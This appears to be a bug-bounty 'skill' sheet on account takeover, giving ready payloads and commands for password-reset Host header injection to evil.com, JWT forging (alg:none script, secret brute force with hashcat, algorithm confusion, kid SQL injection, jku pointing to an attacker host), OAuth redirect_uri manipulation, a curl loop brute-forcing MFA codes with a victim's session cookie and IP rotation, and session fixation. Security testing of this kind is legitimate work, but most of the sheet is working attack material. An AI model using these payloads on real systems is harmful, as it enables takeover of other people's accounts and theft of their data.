# Skill: Authentication Bypass & Account Takeover

## Why This Is Critical
Account takeover = highest impact class after RCE.
Any vulnerability that lets you log in as, or take over, another account
is typically Critical ($5k-$50k+) at any program.

## Attack Vectors

## 1. Password Reset Flaws

### Token Predictability
```bash
# Request reset for attacker@evil.com multiple times
# Compare tokens — are they sequential? Time-based? Weak random?
reset_token_1 = abc123def456
reset_token_2 = abc123def457   # Sequential! Predict victim's token

# Check: does the token contain base64-encoded data?
echo "abc123def456" | base64 -d
# Does it contain timestamp? user_id?
```

### Token Reuse
```bash
# Request a reset token
# Use it to reset password
# Try using the SAME token again → should be invalid
# If it works → token not invalidated after use
```

### Host Header Injection → Token Leakage
```http
POST /forgot-password HTTP/1.1
Host: evil.com        ← attacker controls this
...
email=victim@target.com

# If the app uses Host header to build reset link:
# Reset email sends: http://evil.com/reset?token=VICTIMTOKEN
# Victim clicks → attacker receives token at evil.com server
```

### Response Manipulation
```bash
# Request reset for victim, intercept response
# Original: {"success": false, "message": "Email not found"}
# Change to: {"success": true}
# Does the app then send a reset email? Or expose a token?
```

### Reset Token in Response
```bash
# Some apps return the token directly in the API response
POST /api/forgot-password
{"email": "victim@target.com"}

Response:
{"message": "Email sent", "token": "abc123"}  ← Token leaked!
```

## 2. JWT Vulnerabilities

### Algorithm None Attack
```python
import base64, json

header = base64.b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).decode().rstrip('=')
payload = base64.b64encode(json.dumps({"user_id":1,"role":"admin","email":"victim@target.com"}).encode()).decode().rstrip('=')
token = f"{header}.{payload}."
# No signature — if server accepts alg:none → ATO
```

### Weak Secret Brute Force
```bash
hashcat -a 0 -m 16500 token.jwt /usr/share/wordlists/rockyou.txt
john --wordlist=rockyou.txt --format=HMAC-SHA256 token.jwt

# Common weak secrets:
# secret, password, 123456, your-256-bit-secret, mysecret
```

### Algorithm Confusion (RS256 → HS256)
```python
# If server uses RS256, grab the PUBLIC key
# Forge token signed with HS256 using the PUBLIC key as the HMAC secret
# Server checks with public key (now used as HMAC) → accepts it

# Tools: jwt_tool, python-jwt
python3 jwt_tool.py TOKEN -X k -pk public.pem
```

### KID Injection
```bash
# kid = key ID header — sometimes used in SQL or file path lookup
# SQL injection via kid:
{"kid": "' UNION SELECT 'attacker_secret' --"}
# Path traversal via kid:
{"kid": "../../dev/null"}  # Empty file → empty secret → sign with empty string
```

### JKU/X5U Header Injection
```bash
# jku points to URL where server fetches verification key
# Change jku to your server hosting a crafted JWK Set
{"jku": "https://evil.com/jwks.json"}
# Server fetches your key → you sign the token with matching private key
```

### Tools
```bash
python3 jwt_tool.py TOKEN -t https://target.com/api/admin
# -M at   # All attacks
# -X a    # alg:none
# -X n    # null signature
# -X s    # HMAC-SHA secret brute force
```

## 3. OAuth 2.0 Flaws

### State Parameter Missing/Predictable → CSRF Login
```bash
# If state is missing or static:
# 1. Craft a malicious OAuth link with attacker's code
# 2. Victim clicks → logs into attacker's account
# CSRF on login → attacker can see victim's actions
```

### Redirect URI Manipulation
```bash
# Original: ?redirect_uri=https://target.com/callback
# Try:
?redirect_uri=https://target.com.evil.com/callback
?redirect_uri=https://target.com/callback/../../../evil.com
?redirect_uri=https://target.com/callback?next=https://evil.com
?redirect_uri=https://evil.com%40target.com/callback
# If code leaks to evil.com → exchange for access token → ATO
```

### Code Reuse
```bash
# OAuth authorization code should be single-use
# Try replaying the same code → if it works → code not invalidated
```

### Token Leakage via Referer
```bash
# access_token in URL fragment (#) or query param
# Leaked via Referer header to third-party resources on the page
```

## 4. MFA Bypass

### Code Leakage in Response
```bash
POST /api/mfa/verify
{"code": "wrong"}
Response: {"error": "Invalid code", "debug_code": "482910"}  ← Leaked!
```

### Rate Limit Bypass on OTP
```bash
# 6-digit OTP = 1,000,000 possibilities
# If no rate limit → brute force
for i in $(seq -w 0 999999); do
  curl -s -X POST https://target.com/api/mfa/verify \
    -d "{\"code\": \"$i\"}" -H "Cookie: session=VICTIM_SESSION"
done

# Rate limit bypass: X-Forwarded-For: 1.1.1.1 (rotate IPs)
# Or: rotate user agents
```

### Response Manipulation
```bash
# Original failed response: {"success": false, "mfa_required": true}
# Modify to: {"success": true, "mfa_required": false}
# → Logged in without MFA
```

### Skip MFA Step Entirely
```bash
# After username/password step, server sets partial_auth cookie
# Try accessing authenticated endpoints directly with partial_auth cookie
# Some apps skip MFA check on specific endpoints
```

## 5. Session Management Flaws

### Session Fixation
```bash
# 1. Get a session ID before logging in
# 2. Force victim to use that session ID (via cookie injection in URL)
# 3. Victim logs in → session ID promoted to authenticated
# 4. Use original session ID → now authenticated as victim
```

### Session Not Invalidated on Logout
```bash
# 1. Log in → note session cookie
# 2. Log out
# 3. Replay session cookie → still works → session not invalidated
```

### Concurrent Session Exploitation
```bash
# Log in → get session A
# Change password
# Session A still valid? Should be invalidated → bug
```

## Impact Statement Template
> "An attacker can completely take over any user account without knowing their
> password by exploiting [vulnerability]. By [specific steps], we successfully
> authenticated as user [victim account] and accessed their private data/settings.
> This affects all [X] users on the platform."
